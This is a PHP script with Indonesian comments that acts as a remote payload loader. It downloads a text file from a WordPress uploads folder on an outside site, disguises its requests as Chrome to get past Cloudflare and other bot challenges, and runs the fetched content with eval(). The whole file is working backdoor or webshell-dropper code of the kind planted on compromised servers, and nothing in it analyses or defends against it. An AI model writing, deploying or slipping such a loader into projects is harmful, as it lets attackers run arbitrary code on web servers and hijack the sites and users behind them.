<?php
declare(strict_types=1);
ini_set('display_errors', '1');
error_reporting(E_ALL);

// ---------- fatal error catcher (biar nggak blank) ----------
register_shutdown_function(function () {
    $e = error_get_last();
    if ($e && in_array($e['type'], [E_ERROR, E_PARSE, E_CORE_ERROR, E_COMPILE_ERROR], true)) {
        while (ob_get_level()) ob_end_clean();
        http_response_code(500);
        echo "<pre>FATAL: {$e['message']}\n{$e['file']}:{$e['line']}</pre>";
    }
});

// ---------- config ----------
const TARGET_URL   = 'https://drama.bru.ac.th/wp-content/uploads/waa.txt';   // <<< ganti ini
const MAX_TRIES    = 3;
const COOKIE_DIR   = '/tmp/loader_cookies';
const CHALLENGE_RE = '/just a moment|cf-challenge|challenge-platform|__cf_chl|attention required|'
                   . 'datadome|captcha-delivery|px-captcha|perimeterx|kasada|kpsdk|incapsula|'
                   . 'sucuri_cloudproxy|awswaf|challenges\.cloudflare\.com|g-recaptcha|hcaptcha/i';

// ---------- fetch ----------
function fetch(string $url): ?string {
    if (!is_dir(COOKIE_DIR)) @mkdir(COOKIE_DIR, 0777, true);
    $host = parse_url($url, PHP_URL_HOST) ?: 'default';
    $jar  = COOKIE_DIR . '/' . preg_replace('/[^a-z0-9.-]/i', '_', $host) . '.jar';

    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS      => 5,
        CURLOPT_HTTP_VERSION   => CURL_HTTP_VERSION_2_0,
        CURLOPT_ENCODING       => '',
        CURLOPT_TIMEOUT        => 30,
        CURLOPT_CONNECTTIMEOUT => 15,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_SSL_VERIFYHOST => 2,
        CURLOPT_SSL_CIPHER_LIST => 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:'
            . 'TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:'
            . 'ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:'
            . 'ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:'
            . 'ECDHE-RSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:'
            . 'AES128-GCM-SHA256:AES256-GCM-SHA384:AES128-SHA:AES256-SHA',
        CURLOPT_COOKIEJAR      => $jar,
        CURLOPT_COOKIEFILE     => $jar,
        CURLOPT_USERAGENT      => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                                . 'AppleWebKit/537.36 (KHTML, like Gecko) '
                                . 'Chrome/124.0.0.0 Safari/537.36',
        CURLOPT_HTTPHEADER     => [
            'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'Accept-Language: en-US,en;q=0.9',
            'Cache-Control: max-age=0',
            'Sec-Fetch-Dest: document',
            'Sec-Fetch-Mode: navigate',
            'Sec-Fetch-Site: none',
            'Sec-Fetch-User: ?1',
            'Upgrade-Insecure-Requests: 1',
            'sec-ch-ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
            'sec-ch-ua-mobile: ?0',
            'sec-ch-ua-platform: "Windows"',
            'Priority: u=0, i',
        ],
    ]);

    $body = curl_exec($ch);
    $err  = curl_error($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if (!is_string($body) || trim($body) === '') {
        return null;
    }
    if (preg_match(CHALLENGE_RE, $body)) {
        return null;
    }
    if ($code >= 400) {
        return null;
    }
    return $body;
}

// ---------- retry wrapper ----------
function fetch_robust(string $url): string {
    $last = 'no attempt';
    for ($i = 0; $i < MAX_TRIES; $i++) {
        $b = fetch($url);
        if ($b !== null) {
            return $b;
        }
        $last = "try #$i: empty/challenge/http-error";
        sleep(1 + $i * 2);
    }
    throw new RuntimeException("fetch gagal ($last)");
}

// ---------- payload normalizer ----------
function normalize_payload(string $code): string {
    // strip UTF-8 BOM
    $code = preg_replace('/^\xEF\xBB\xBF/', '', $code);

    // payload mulai dengan <?= (short echo)
    if (preg_match('/^\s*<\?=/i', $code)) {
        $code = preg_replace('/^\s*<\?=\s*/i', 'echo ', $code, 1);
        return $code;
    }

    // payload mulai dengan <?php  → strip tag-nya (kita udah di dalam PHP)
    if (preg_match('/^\s*<\?php\b/i', $code)) {
        $code = preg_replace('/^\s*<\?php\b/i', '', $code, 1);
        return $code;
    }

    // payload mulai dengan <  (HTML mentah tanpa PHP tag) → bungkus biar di-echo
    if (preg_match('/^\s*</', $code)) {
        return '?>' . $code . '<?php ';
    }

    // payload sudah PHP murni tanpa tag (misal `echo "hi";`)
    return $code;
}

// ---------- main ----------
ob_start();
try {
    $raw  = fetch_robust(TARGET_URL);
    $code = normalize_payload($raw);

    if (trim($code) === '') {
        throw new RuntimeException('payload kosong setelah normalize');
    }

    // Debug: uncomment kalau masih error
    // echo "<pre>"; echo htmlspecialchars(substr($raw, 0, 500)); exit;

    eval($code);

} catch (Throwable $e) {
    while (ob_get_level()) ob_end_clean();
    http_response_code(500);
    echo '<pre>ERR: ' . htmlspecialchars($e->getMessage()) . '</pre>';
    exit;
}
ob_end_flush();